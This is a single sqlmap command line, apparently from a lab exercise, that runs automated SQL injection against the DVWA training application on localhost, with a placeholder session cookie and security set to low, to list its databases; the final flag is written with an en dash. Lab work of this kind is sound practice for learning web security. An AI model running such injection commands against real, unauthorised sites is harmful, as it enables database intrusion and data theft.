sqlmap -u "http://127.0.0.1/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit " --cookie="PHPSESSID=YOUR_SESSION_ID; security=low" --batch –dbs 
